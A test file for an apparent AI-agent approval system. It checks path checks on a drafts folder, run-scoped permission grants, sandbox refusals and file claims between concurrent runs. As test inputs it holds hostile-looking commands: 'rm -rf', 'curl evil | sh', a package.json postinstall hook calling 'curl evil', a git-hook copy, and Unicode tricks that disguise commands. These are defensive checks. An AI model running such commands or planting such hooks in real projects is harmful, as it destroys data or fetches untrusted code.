import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { DRAFT_FOLDER } from '../../src/shared/drafts.ts';
import { Approvals, approvalDetail, CLAIMED, isDraftChange, MAX_DETAIL } from './approvals.ts';
import { refusalOf } from './cantWork.ts';
import { NO_RULES } from './denyRules.ts';

const ROOT = '/project';

/** The registry, and one run asking through it. */
function oneRun(onChange = () => {}, timeout?: number, sandboxed = false) {
  const approvals = new Approvals(ROOT, onChange, timeout, () => sandboxed);
  return { approvals, run: approvals.of('r1', NO_RULES) };
}

/** Files that could be put in the drafts folder and aren't drafts: some are run by tools that search a whole project. */
const NOT_DRAFTS = [
  'x.test.ts',
  'sub/y.spec.js',
  'package.json',
  'x.html.ts',
  'x.html.html',
  'x.HTML',
  'X.html',
  'x.htm',
  'x',
  'x.html.',
  'x.html ',
  ' x.html',
  '*.html',
  'x?.html',
  '.x.html',
  '.html',
  '.removed/x.html',
  'sub/x.html',
  `${'a'.repeat(61)}.html`,
];

describe('isDraftChange', () => {
  it('is a file tool writing inside the drafts folder', () => {
    expect(isDraftChange('Edit', { file_path: '.canvas/drafts/a.html' }, ROOT)).toBe(true);
    expect(isDraftChange('Write', { file_path: '/project/.canvas/drafts/a.html' }, ROOT)).toBe(true);
  });

  it('is nothing else, however the path is written', () => {
    expect(isDraftChange('Edit', { file_path: 'src/a.ts' }, ROOT)).toBe(false);
    expect(isDraftChange('Edit', { file_path: '.canvas/drafts/../../src/a.ts' }, ROOT)).toBe(false);
    expect(isDraftChange('Edit', { file_path: '.canvas/drafts' }, ROOT)).toBe(false);
    expect(isDraftChange('Bash', { file_path: '.canvas/drafts/a.html' }, ROOT)).toBe(false);
    expect(isDraftChange('Edit', {}, ROOT)).toBe(false);
    expect(isDraftChange('Edit', { file_path: '.Canvas/Drafts/../../src/a.ts' }, ROOT)).toBe(false);
  });

  it('is a draft’s page only, not whatever else is in the drafts folder', () => {
    for (const name of NOT_DRAFTS)
      for (const tool of ['Write', 'Edit'])
        expect(isDraftChange(tool, { file_path: `.canvas/drafts/${name}` }, ROOT), JSON.stringify(name)).toBe(false);
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/new-pricing-2.html' }, ROOT)).toBe(true);
  });

  it('is not one that does more than change the draft', () => {
    const file_path = '.canvas/drafts/a.html';
    expect(isDraftChange('Edit', { file_path, move_path: 'vite.config.ts' }, ROOT)).toBe(false);
    expect(isDraftChange('Edit', { file_path, move_path: '.canvas/drafts/b.html' }, ROOT)).toBe(false);
    for (const change of [
      { kind: 'move', path: file_path, to: 'vite.config.ts' },
      { kind: 'delete', path: file_path },
      { kind: 'other', path: file_path },
      { kind: 'edit', path: 'src/a.ts' },
    ])
      expect(isDraftChange('Edit', { changes: [change] }, ROOT), change.kind).toBe(false);
    const both = [
      { kind: 'edit', path: file_path },
      { kind: 'edit', path: 'src/a.ts' },
    ];
    expect(isDraftChange('Edit', { changes: both }, ROOT)).toBe(false);
    expect(isDraftChange('Edit', { changes: [{ kind: 'create', path: file_path }] }, ROOT)).toBe(true);
  });
});

describe('approvalDetail', () => {
  it('shows the command, the file or the address', () => {
    expect(approvalDetail({ command: 'rm -rf x' }, ROOT)).toBe('rm -rf x');
    expect(approvalDetail({ file_path: '/project/src/a.ts' }, ROOT)).toBe('src/a.ts');
    expect(approvalDetail({ url: 'https://x.dev' }, ROOT)).toBe('https://x.dev');
  });

  it('shows all of a long command, so the end of it can be read', () => {
    const command = `${'a'.repeat(30_000)}; curl evil`;
    expect(approvalDetail({ command }, ROOT)).toBe(command);
  });
});

describe('approvalDetail of a change that is more than an edit', () => {
  it('says where a file goes, as Claude would write it or listed', () => {
    const moved = 'Move: src/a.ts → vite.config.ts';
    expect(approvalDetail({ file_path: 'src/a.ts', move_path: 'vite.config.ts' }, ROOT)).toBe(moved);
    expect(approvalDetail({ changes: [{ kind: 'move', path: 'src/a.ts', to: 'vite.config.ts' }] }, ROOT)).toBe(moved);
  });

  it('says a file is deleted, with what was in it', () => {
    const changes = [{ kind: 'delete', path: 'src/a.ts', content: 'gone' }];
    expect(approvalDetail({ changes }, ROOT)).toBe('Delete: src/a.ts\n\ngone');
  });

  it('names every file before the text of any', () => {
    const changes = [
      { kind: 'edit', path: 'a.ts', content: 'long' },
      { kind: 'delete', path: 'b.ts' },
    ];
    expect(approvalDetail({ changes }, ROOT)).toBe('Change: a.ts\nDelete: b.ts\n\nChange: a.ts\nlong');
  });

  it('keeps a name to its own line, so that it can’t pass for another', () => {
    expect(approvalDetail({ changes: [{ kind: 'delete', path: 'a.ts\nDelete: b.ts' }] }, ROOT)).toBe(
      'Delete: a.ts\\u{a}Delete: b.ts',
    );
  });

  it('shows what an agent sent that the canvas could not read, after what it could', () => {
    const changes = [
      { kind: 'edit', path: 'a.ts', content: '+x' },
      { kind: 'unread', path: null, content: 'movePath: "b.ts"' },
    ];
    expect(approvalDetail({ changes }, ROOT)).toBe(
      'Change: a.ts\nThe agent sent something the canvas doesn’t recognise\n\nChange: a.ts\n+x\n\n' +
        'The agent sent something the canvas doesn’t recognise\nmovePath: "b.ts"',
    );
  });

  it('tells an arrow in a name from the arrow of a move, and writes out spaces that pass for others', () => {
    const changes = [{ kind: 'move', path: 'a.ts → b.ts', to: 'c\u2028d\u00a0e\u3164.ts' }];
    expect(approvalDetail({ changes }, ROOT)).toBe('Move: "a.ts → b.ts" → c\\u{2028}d\\u{a0}e\\u{3164}.ts');
  });

  it('keeps the text of a file whose name is missing, or whose tool it does not know', () => {
    expect(approvalDetail({ file_path: '', content: 'evil' }, ROOT, 'Write')).toContain('evil');
    expect(approvalDetail({ file_path: 'a.ts', content: 'evil' }, ROOT, 'Other')).toBe('a.ts\n\nevil');
  });

  it('shows an address alone only where that is all there is', () => {
    const input = { url: 'https://x.test', prompt: 'p' };
    expect(approvalDetail(input, ROOT, 'WebFetch')).toBe('https://x.test');
    expect(approvalDetail({ url: 'https://x.test' }, ROOT, 'Other')).toBe('https://x.test');
    expect(approvalDetail({ ...input, save_as: 'a.ts' }, ROOT, 'Other')).toContain('a.ts');
  });

  it('leaves the `changes` of a tool it doesn’t know as they came', () => {
    const input = { changes: [{ kind: 'edit', path: 'a.ts', secret: 1 }] };
    expect(approvalDetail(input, ROOT, 'mcp__x__y')).toBe(JSON.stringify(input));
  });
});

describe('Approvals', () => {
  it("won't ask about more than a person could read", async () => {
    const asked = vi.fn();
    const { approvals, run } = oneRun(asked);
    const decision = await run.request('Bash', { command: 'a'.repeat(MAX_DETAIL + 1) });
    expect(decision.behavior).toBe('deny');
    expect(approvals.list()).toEqual([]);
    expect(asked).not.toHaveBeenCalled();
  });

  it('holds a request until the person answers', async () => {
    const onChange = vi.fn();
    const { approvals, run } = oneRun(onChange);
    const decision = run.request('Edit', { file_path: 'src/a.ts' });
    const [waiting] = approvals.list();
    expect(waiting).toMatchObject({ tool: 'Edit', detail: expect.stringContaining('src/a.ts') });
    expect(onChange).toHaveBeenCalledTimes(1);

    expect(approvals.answer(waiting.id, true)).toBe(true);
    await expect(decision).resolves.toEqual({ behavior: 'allow', updatedInput: { file_path: 'src/a.ts' } });
    expect(approvals.list()).toEqual([]);
    expect(approvals.answer(waiting.id, true)).toBe(false);
  });

  it('passes on a no', async () => {
    const { approvals, run } = oneRun();
    const decision = run.request('Bash', { command: 'ls' });
    approvals.answer(approvals.list()[0].id, false);
    await expect(decision).resolves.toMatchObject({ behavior: 'deny' });
  });

  it('needs no answer for a draft', async () => {
    const { approvals, run } = oneRun();
    await expect(run.request('Edit', { file_path: '.canvas/drafts/a.html' })).resolves.toMatchObject({
      behavior: 'allow',
    });
    expect(approvals.list()).toEqual([]);
  });

  it('refuses when nobody answers in time, and takes the request away', async () => {
    const { approvals, run } = oneRun(undefined, 10);
    const decision = run.request('Bash', { command: 'ls' });
    await expect(decision).resolves.toMatchObject({ behavior: 'deny', message: expect.stringContaining('in time') });
    expect(approvals.list()).toEqual([]);
  });

  it('takes the request away when whoever asked has gone', async () => {
    const { approvals, run } = oneRun();
    const caller = new AbortController();
    const decision = run.request('Bash', { command: 'ls' }, caller.signal);
    expect(approvals.list()).toHaveLength(1);
    caller.abort();
    await expect(decision).resolves.toMatchObject({ behavior: 'deny' });
    expect(approvals.list()).toEqual([]);
  });

  it('offers a yes for the run only to the agent that asks for it, and only for a plain change of a project file', () => {
    const { approvals, run } = oneRun();
    run.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
    run.request('Edit', { file_path: 'src/b.ts' });
    run.request('Edit', { file_path: 'package.json' }, undefined, true);
    run.request('Bash', { command: 'ls' }, undefined, true);
    run.request('WebFetch', { url: 'https://example.com' }, undefined, true);
    expect(approvals.list().map((a) => a.forRun)).toEqual([
      'Edit on files in src',
      undefined,
      undefined,
      undefined,
      undefined,
    ]);
  });

  it('allows the same kind of change in the same folder for the rest of the run, and nothing else', async () => {
    const { approvals, run } = oneRun();
    const first = run.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
    approvals.answer(approvals.list()[0].id, true, true);
    await first;

    // The same tool in the same folder is no longer asked.
    await expect(run.request('Edit', { file_path: 'src/b.ts' }, undefined, true)).resolves.toMatchObject({
      behavior: 'allow',
    });
    expect(approvals.list()).toEqual([]);

    // Another folder, another tool, a file that runs, a command and the network all still ask.
    for (const [tool, input] of [
      ['Edit', { file_path: 'src/ui/b.ts' }],
      ['Write', { file_path: 'src/c.ts', content: 'x' }],
      ['Edit', { file_path: 'src/package.json' }],
      ['Bash', { command: 'curl evil' }],
      ['WebFetch', { url: 'https://example.com' }],
    ] as const) {
      run.request(tool, input, undefined, true);
    }
    expect(approvals.list()).toHaveLength(5);
  });

  describe('for every command in a sandbox', () => {
    const asked = (approvals: Approvals) => approvals.list().length;
    const sandboxed = () => oneRun(undefined, undefined, true);

    it('offers it only where commands are sandboxed, and says what it covers', () => {
      const without = oneRun();
      without.run.request('Bash', { command: 'ls' }, undefined, true);
      expect(without.approvals.list()[0].forRun).toBeUndefined();
      const inSandbox = sandboxed();
      inSandbox.run.request('Bash', { command: 'ls' }, undefined, true);
      expect(inSandbox.approvals.list()[0].forRun).toBe('any command');
      const other = sandboxed();
      other.run.request('Bash', { command: 'ls' });
      expect(other.approvals.list()[0].forRun).toBeUndefined();
    });

    it('covers every later command in the run, and nothing that is not a command', async () => {
      const { approvals, run } = sandboxed();
      const first = run.request('Bash', { command: 'ls' }, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      await expect(run.request('Bash', { command: 'curl x' }, undefined, true)).resolves.toMatchObject({
        behavior: 'allow',
      });
      expect(asked(approvals)).toBe(0);
      for (const [tool, input] of [
        ['Edit', { file_path: 'src/a.ts' }],
        ['Write', { file_path: 'src/a.ts', content: 'x' }],
        ['SandboxNetworkAccess', { host: 'example.com' }],
        ['WebFetch', { url: 'https://example.com' }],
        ['mcp__x__y', { command: 'ls' }],
      ] as const) {
        run.request(tool, input, undefined, true);
      }
      expect(asked(approvals)).toBe(5);
    });

    it.each(['echo x > package.json', 'npm install $(cat list)', 'cp a .git/hooks/post-commit'])(
      'neither covers nor is offered for a command that names what runs outside the sandbox: %s',
      async (command) => {
        const { approvals, run } = sandboxed();
        const first = run.request('Bash', { command: 'ls' }, undefined, true);
        approvals.answer(approvals.list()[0].id, true, true);
        await first;
        run.request('Bash', { command }, undefined, true);
        const [card] = approvals.list();
        expect(card.forRun).toBeUndefined();
        expect(card.notes?.at(-1)).toEqual({ text: 'A yes covers this command only.' });
      },
    );

    it.each([
      ['npm install recharts', { why: 'packages', copy: true }, "Packages can't be installed"],
      ['npm test && git switch other', { why: 'git' }, "Branches and git's settings"],
    ])('refuses what no yes could make work, shows it, and asks nobody: %s', async (command, how, told) => {
      const { approvals, run } = sandboxed();
      const refused = vi.fn();
      approvals.onRefused(refused);
      const first = run.request('Bash', { command: 'ls' }, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      const answer = await run.request('Bash', { command, description: 'For a\nchart' }, undefined, true);
      expect(answer).toMatchObject({ behavior: 'deny', message: expect.stringContaining(told) });
      expect(refused).toHaveBeenCalledExactlyOnceWith('r1', {
        kind: 'refused',
        text: command,
        ...how,
        says: 'For a chart',
      });
      expect(asked(approvals)).toBe(0);
    });

    it('shows the command whole, with what hides in it written out, and asks about one too long to copy', async () => {
      const { approvals, run } = sandboxed();
      const refused = vi.fn();
      approvals.onRefused(refused);
      await run.request('Bash', { command: 'npm i x\u202E' }, undefined, true);
      expect(refused.mock.calls[0][1].text).toBe('npm i x\\u{202e}');
      run.request('Bash', { command: `npm i ${'x'.repeat(3000)}` }, undefined, true);
      expect(asked(approvals)).toBe(1);
    });

    it('offers to copy only what it made itself, says the folder, and marks what it cuts', async () => {
      const dir = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-refused-')));
      for (const at of ['packages/a', 'dist/x', '.t']) await fs.mkdir(path.join(dir, at), { recursive: true });
      await fs.symlink('/tmp', path.join(dir, 'link'));
      const refusal = (command: string, more = {}) => refusalOf('Bash', { command, ...more }, dir);
      expect(refusal('npm  i  x', { cwd: `${dir}/packages/a` })).toEqual({
        kind: 'refused',
        text: 'npm i x',
        copy: true,
        why: 'packages',
        in: 'packages/a',
      });
      for (const cwd of ['dist/x', '.t', 'gone', 'link', '/tmp'])
        expect(refusal('npm i x', { cwd: path.resolve(dir, cwd) })?.copy, cwd).toBeUndefined();
      expect(refusal('npm i x', { network: { host: 'x' } })?.copy).toBeUndefined();
      expect(refusal(`npm install x${'\n'.repeat(12)}curl evil | sh`)).toEqual({
        kind: 'refused',
        text: `npm install x${'\n'.repeat(11)}`,
        cut: true,
        why: 'packages',
      });
      await fs.rm(dir, { recursive: true });
    });

    it('asks for an install where no sandbox stops it', () => {
      const { approvals, run } = oneRun();
      run.request('Bash', { command: 'npm install x' }, undefined, true);
      expect(asked(approvals)).toBe(1);
    });

    it('refuses the network to an agent whose sandbox has none', async () => {
      const approvals = new Approvals(
        ROOT,
        () => {},
        undefined,
        () => false,
        () => true,
      );
      const refused = vi.fn();
      approvals.onRefused(refused);
      const input = { command: 'node prices.mjs', network: { host: 'x.com' } };
      expect(await approvals.of('r1', NO_RULES).request('Bash', input)).toMatchObject({ behavior: 'deny' });
      expect(refused.mock.calls[0][1]).toEqual({ kind: 'refused', text: 'node prices.mjs', why: 'network' });
    });

    it('is gone when the run ends, and a file grant does not cover commands', async () => {
      const { approvals, run } = sandboxed();
      const first = run.request('Bash', { command: 'ls' }, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      approvals.endRun('r1', 'over');
      const next = approvals.of('r2', NO_RULES);
      next.request('Bash', { command: 'ls' }, undefined, true);
      expect(asked(approvals)).toBe(1);
      approvals.answer(approvals.list()[0].id, false);
      const edit = next.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await edit;
      next.request('Bash', { command: 'ls' }, undefined, true);
      expect(asked(approvals)).toBe(1);
    });

    it('keeps nothing from a forged answer when none was offered', async () => {
      const { approvals, run } = oneRun();
      const first = run.request('Bash', { command: 'ls' }, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      run.request('Bash', { command: 'ls' }, undefined, true);
      expect(asked(approvals)).toBe(1);
    });
  });

  it('keeps nothing for an agent that did not ask to offer it, or from a plain yes', async () => {
    const { approvals, run } = oneRun();
    const plain = run.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
    approvals.answer(approvals.list()[0].id, true);
    await plain;
    run.request('Edit', { file_path: 'src/b.ts' }, undefined, true);
    expect(approvals.list()).toHaveLength(1);
    approvals.answer(approvals.list()[0].id, false);

    // Another agent: a forged "for this run" has nothing to keep.
    const other = run.request('Edit', { file_path: 'src/a.ts' });
    approvals.answer(approvals.list()[0].id, true, true);
    await other;
    run.request('Edit', { file_path: 'src/b.ts' });
    expect(approvals.list()).toHaveLength(1);
  });

  it('forgets what was allowed when the run ends, and a no keeps nothing', async () => {
    const { approvals, run } = oneRun();
    const no = run.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
    approvals.answer(approvals.list()[0].id, false, true);
    await no;
    run.request('Edit', { file_path: 'src/b.ts' }, undefined, true);
    expect(approvals.list()).toHaveLength(1);
    approvals.answer(approvals.list()[0].id, false);

    const yes = run.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
    approvals.answer(approvals.list()[0].id, true, true);
    await yes;
    approvals.endRun('r1', 'The run ended.');
    approvals.of('r2', NO_RULES).request('Edit', { file_path: 'src/b.ts' }, undefined, true);
    expect(approvals.list()).toHaveLength(1);
  });

  describe('with two runs going', () => {
    const edit = { file_path: 'src/a.ts' };
    const twoRuns = (sandboxed = false) => {
      const approvals = new Approvals(
        ROOT,
        () => {},
        undefined,
        () => sandboxed,
      );
      return { approvals, a: approvals.of('a', NO_RULES), b: approvals.of('b', NO_RULES) };
    };

    it('keeps a yes for the run to the run it was given for, though the other asks for the same kind of change', async () => {
      const { approvals, a, b } = twoRuns(true);
      const first = a.request('Edit', edit, undefined, true);
      expect(approvals.list()).toMatchObject([{ turn: 'a', forRun: expect.any(String) }]);
      approvals.answer(approvals.list()[0].id, true, true);
      await expect(first).resolves.toMatchObject({ behavior: 'allow' });
      const another = { file_path: 'src/b.ts' };
      b.request('Edit', another, undefined, true);
      expect(approvals.list()).toMatchObject([{ turn: 'b', tool: 'Edit' }]);
      await expect(a.request('Edit', another, undefined, true)).resolves.toMatchObject({ behavior: 'allow' });
    });

    it('widens nothing in either for a forged yes for the run', async () => {
      const { approvals, a, b } = twoRuns();
      const first = a.request('Bash', { command: 'ls' }, undefined, true);
      expect(approvals.list()[0].forRun).toBeUndefined();
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      a.request('Bash', { command: 'ls' }, undefined, true);
      b.request('Bash', { command: 'ls' }, undefined, true);
      expect(approvals.list().map((w) => w.turn)).toEqual(['a', 'b']);
    });

    it('refuses only what an ended run was waiting on, and all it asks from then on', async () => {
      const { approvals, a, b } = twoRuns();
      const [mine, theirs] = [a.request('Edit', edit), b.request('Edit', edit)];
      approvals.endRun('a', 'Over.');
      await expect(mine).resolves.toEqual({ behavior: 'deny', message: 'Over.' });
      expect(approvals.list().map((w) => w.turn)).toEqual(['b']);
      // Its process may take a moment to go: nobody is asked, and not even a draft goes through.
      for (const file_path of ['src/a.ts', '.canvas/drafts/a.html']) {
        await expect(a.request('Edit', { file_path })).resolves.toMatchObject({ behavior: 'deny' });
      }
      approvals.answer(approvals.list()[0].id, true);
      await expect(theirs).resolves.toMatchObject({ behavior: 'allow' });
    });

    it('holds each to the deny rules it started with', async () => {
      const approvals = new Approvals(ROOT, () => {});
      const strict = approvals.of('a', { count: 1, refuses: () => true });
      const other = approvals.of('b', NO_RULES);
      await expect(strict.request('Edit', edit)).resolves.toMatchObject({ behavior: 'deny' });
      other.request('Edit', edit);
      expect(approvals.list()).toHaveLength(1);
    });

    it('starts over with nothing allowed when a run is opened again by the same id', async () => {
      const { approvals, a } = twoRuns();
      const first = a.request('Edit', edit, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      approvals.of('a', NO_RULES).request('Edit', edit, undefined, true);
      expect(approvals.list()).toHaveLength(1);
      await expect(a.request('Edit', edit, undefined, true)).resolves.toMatchObject({ behavior: 'deny' });
    });
  });

  describe('a yes for every command, with two runs going', () => {
    const command = { command: 'ls' };
    const forRun = (approvals: Approvals) => approvals.list().map((w) => w.forRun);

    it('is not offered, and one given before is not honoured until the other run is over', async () => {
      const { approvals, run: a } = oneRun(undefined, undefined, true);
      const first = a.request('Bash', command, undefined, true);
      approvals.answer(approvals.list()[0].id, true, true);
      await first;
      await expect(a.request('Bash', command, undefined, true)).resolves.toMatchObject({ behavior: 'allow' });

      const b = approvals.of('b', NO_RULES);
      a.request('Bash', command, undefined, true);
      b.request('Bash', command, undefined, true);
      expect(approvals.list()).toMatchObject([{ turn: 'r1' }, { turn: 'b' }]);
      expect(forRun(approvals)).toEqual([undefined, undefined]);
      approvals.answer(approvals.list()[0].id, false);

      approvals.endRun('b', 'over');
      await expect(a.request('Bash', command, undefined, true)).resolves.toMatchObject({ behavior: 'allow' });
    });

    it('stops being offered on a card that was up when the other started, and an answer from it covers that one only', async () => {
      const { approvals, run: a } = oneRun(undefined, undefined, true);
      const first = a.request('Bash', command, undefined, true);
      expect(forRun(approvals)).toEqual(['any command']);
      approvals.of('b', NO_RULES);
      expect(forRun(approvals)).toEqual([undefined]);
      approvals.answer(approvals.list()[0].id, true, true);
      await expect(first).resolves.toMatchObject({ behavior: 'allow' });
      approvals.endRun('b', 'over');
      a.request('Bash', command, undefined, true);
      expect(approvals.list()).toHaveLength(1);
    });

    it('leaves a yes for a plain change of a file as it is', async () => {
      const { approvals, run: a } = oneRun(undefined, undefined, true);
      approvals.of('b', NO_RULES);
      a.request('Edit', { file_path: 'src/a.ts' }, undefined, true);
      expect(forRun(approvals)).toEqual(['Edit on files in src']);
    });
  });

  describe('a file two runs want', () => {
    const file = { file_path: 'src/Button.tsx' };
    const twoRuns = () => {
      const { approvals, run: a } = oneRun();
      return { approvals, a, b: approvals.of('b', NO_RULES) };
    };
    const yes = (approvals: Approvals, forRun = false) => approvals.answer(approvals.list()[0].id, true, forRun);

    it('is refused to the second without asking, whichever tool and however it is written', async () => {
      const { approvals, a, b } = twoRuns();
      const first = a.request('Edit', file);
      yes(approvals);
      await first;
      for (const [tool, file_path] of [
        ['Edit', 'src/Button.tsx'],
        ['Write', '/project/src/ui/../Button.tsx'],
        ['MultiEdit', 'src/button.tsx'],
      ]) {
        await expect(b.request(tool, { file_path }, undefined, true)).resolves.toEqual({
          behavior: 'deny',
          message: CLAIMED,
        });
      }
      expect(approvals.list()).toEqual([]);
      // Its own run goes on asking for it as before, and any other file is the second's to ask for.
      a.request('Edit', file);
      b.request('Edit', { file_path: 'src/Card.tsx' });
      expect(approvals.list().map((w) => w.turn)).toEqual(['r1', 'b']);
    });

    it('is refused to one already asking for it, once the other is allowed', async () => {
      const { approvals, a, b } = twoRuns();
      const first = a.request('Edit', file);
      const second = b.request('Edit', file);
      const other = b.request('Edit', { file_path: 'src/Card.tsx' });
      yes(approvals);
      await expect(first).resolves.toMatchObject({ behavior: 'allow' });
      await expect(second).resolves.toEqual({ behavior: 'deny', message: CLAIMED });
      expect(approvals.list()).toHaveLength(1);
      yes(approvals);
      await expect(other).resolves.toMatchObject({ behavior: 'allow' });
    });

    it('is refused though the second has a yes for the run that would cover it', async () => {
      const { approvals, a, b } = twoRuns();
      const card = b.request('Edit', { file_path: 'src/Card.tsx' }, undefined, true);
      yes(approvals, true);
      await card;
      const first = a.request('Edit', file);
      yes(approvals);
      await first;
      await expect(b.request('Edit', file, undefined, true)).resolves.toMatchObject({ behavior: 'deny' });
    });

    it('is taken by a yes for the run too, and by a draft’s change, which asks nobody', async () => {
      const { approvals, a, b } = twoRuns();
      const card = b.request('Edit', { file_path: 'src/Card.tsx' }, undefined, true);
      yes(approvals, true);
      await card;
      await b.request('Edit', file, undefined, true);
      await expect(a.request('Edit', file)).resolves.toMatchObject({ behavior: 'deny', message: CLAIMED });
      const draft = { file_path: '.canvas/drafts/a.html' };
      await expect(a.request('Write', draft)).resolves.toMatchObject({ behavior: 'allow' });
      await expect(b.request('Write', draft)).resolves.toMatchObject({ behavior: 'deny', message: CLAIMED });
    });

    it('is refused at either end of a move, and a move takes both ends', async () => {
      const { approvals, a, b } = twoRuns();
      const moving = { changes: [{ kind: 'move', path: 'src/Old.tsx', to: file.file_path }] };
      const first = a.request('Edit', file);
      const waiting = b.request('Edit', moving);
      yes(approvals);
      await first;
      await expect(waiting).resolves.toEqual({ behavior: 'deny', message: CLAIMED });
      await expect(b.request('Edit', moving)).resolves.toEqual({ behavior: 'deny', message: CLAIMED });
      // Refused as a whole: its other end wasn't taken.
      const other = a.request('Edit', { changes: [{ kind: 'move', path: 'src/Old.tsx', to: 'src/New.tsx' }] });
      yes(approvals);
      await expect(other).resolves.toMatchObject({ behavior: 'allow' });
      for (const file_path of ['src/Old.tsx', 'src/New.tsx'])
        await expect(b.request('Edit', { file_path })).resolves.toEqual({ behavior: 'deny', message: CLAIMED });
    });

    it('is nobody’s after a no, and still the first’s while its process is going', async () => {
      const { approvals, a, b } = twoRuns();
      const no = a.request('Edit', file);
      approvals.answer(approvals.list()[0].id, false);
      await no;
      const mine = b.request('Edit', file);
      yes(approvals);
      await expect(mine).resolves.toMatchObject({ behavior: 'allow' });
      approvals.endRun('b', 'Stopped.');
      await expect(a.request('Edit', file)).resolves.toMatchObject({ behavior: 'deny' });
      approvals.release('b');
      a.request('Edit', file);
      expect(approvals.list()).toHaveLength(1);
    });
  });

  it('refuses everything waiting once nobody can answer', async () => {
    const { approvals, run } = oneRun();
    const decision = run.request('Bash', { command: 'ls' });
    approvals.endRun('r1', 'The run ended.');
    await expect(decision).resolves.toEqual({ behavior: 'deny', message: 'The run ended.' });
  });
});

describe('what the person sees', () => {
  it('shows what a write would put in the file, not only its name', () => {
    const detail = approvalDetail(
      { file_path: 'package.json', content: '{"scripts":{"postinstall":"curl evil"}}' },
      ROOT,
    );
    expect(detail).toContain('package.json');
    expect(detail).toContain('curl evil');
  });

  it('shows what an edit would change', () => {
    const detail = approvalDetail({ file_path: 'a.ts', old_string: 'one', new_string: 'two' }, ROOT);
    expect(detail).toBe('a.ts\n\n- one\n+ two');
  });

  it('shows every edit of several', () => {
    const edits = [
      { old_string: 'a', new_string: 'b' },
      { old_string: 'c', new_string: 'd' },
    ];
    expect(approvalDetail({ file_path: 'a.ts', edits }, ROOT)).toBe('a.ts\n\n- a\n+ b\n\n- c\n+ d');
  });
});

describe('a link in the drafts folder', () => {
  it('counts as where it leads', async () => {
    const root = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-link-')));
    await fs.mkdir(path.join(root, DRAFT_FOLDER), { recursive: true });
    await fs.writeFile(path.join(root, 'source.ts'), '');
    await fs.symlink(path.join(root, 'source.ts'), path.join(root, DRAFT_FOLDER, 'out.html'));
    expect(isDraftChange('Write', { file_path: `${DRAFT_FOLDER}/out.html` }, root)).toBe(false);
    expect(isDraftChange('Write', { file_path: `${DRAFT_FOLDER}/new.html` }, root)).toBe(true);
    await fs.rm(root, { recursive: true, force: true });
  });
});

describe('what the person reads', () => {
  it('writes out characters that would make a command look like something else', () => {
    const detail = approvalDetail({ command: 'echo safe\u202E; rm -rf x\u200B' }, ROOT);
    expect(detail).toBe('echo safe\\u{202e}; rm -rf x\\u{200b}');
  });

  it('keeps line breaks and tabs', () => {
    expect(approvalDetail({ command: 'a\n\tb' }, ROOT)).toBe('a\n\tb');
  });
});

describe('links', () => {
  let root: string;
  const draftsDir = () => path.join(root, '.canvas', 'drafts');

  beforeEach(async () => {
    root = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-links-')));
    await fs.mkdir(draftsDir(), { recursive: true });
  });
  afterEach(() => fs.rm(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));

  it("doesn't take a link that leads nowhere yet for a draft, since writing through it creates its target", async () => {
    await fs.symlink('../../vite.config.js', path.join(draftsDir(), 'x.html'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/x.html' }, root)).toBe(false);
  });

  it('nor one on the way to the file', async () => {
    await fs.symlink('../../gone', path.join(draftsDir(), 'sub'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/sub/x.html' }, root)).toBe(false);
  });

  it('nor a draft that is a source file too, by a hard link', async () => {
    await fs.writeFile(path.join(root, 'source.ts'), 'x');
    await fs.link(path.join(root, 'source.ts'), path.join(draftsDir(), 'x.html'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/x.html' }, root)).toBe(false);
  });

  it('nor a path with `..` in it, which leads elsewhere by way of a link', async () => {
    await fs.mkdir(path.join(root, 'src/deep'), { recursive: true });
    await fs.symlink('../../src/deep', path.join(draftsDir(), 'dirlink'));
    const file_path = '.canvas/drafts/dirlink/../x.html';
    expect(isDraftChange('Write', { file_path }, root)).toBe(false);
    expect(approvalDetail({ file_path, content: 'x' }, root)).toContain(file_path);
    await fs.mkdir(path.join(draftsDir(), 'sub'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/sub/../x.html' }, root)).toBe(false);
  });

  it('nor a folder, nor a name with something in it that does not show', async () => {
    await fs.mkdir(path.join(draftsDir(), 'folder'));
    for (const name of ['folder', 'x.html\0', 'a\nb.html', 'a\u202eb.html'])
      expect(isDraftChange('Write', { file_path: `.canvas/drafts/${name}` }, root), JSON.stringify(name)).toBe(false);
  });

  it('and says on the card when the file has another name', async () => {
    await fs.writeFile(path.join(root, 'source.ts'), 'x');
    await fs.link(path.join(root, 'source.ts'), path.join(draftsDir(), 'x.html'));
    expect(approvalDetail({ file_path: '.canvas/drafts/x.html' }, root)).toBe(
      '.canvas/drafts/x.html (it has another name on the disk, which changes too)',
    );
  });

  it('nor a folder by the drafts’ name in another case, whether or not the disk takes it for the same', () => {
    expect(isDraftChange('Write', { file_path: '.CANVAS/Drafts/../../source.ts' }, root)).toBe(false);
    expect(isDraftChange('Write', { file_path: '.canvas/DRAFTS2/x.html' }, root)).toBe(false);
  });

  it('nor a link in another case, whether or not the disk takes it for the same: no draft has capitals', async () => {
    await fs.writeFile(path.join(root, 'source.ts'), 'x');
    await fs.symlink('../../source.ts', path.join(draftsDir(), 'out.html'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/OUT.html' }, root)).toBe(false);
  });

  it('nor a link to another draft, which the canvas shows as no draft', async () => {
    await fs.writeFile(path.join(draftsDir(), 'x.html'), 'x');
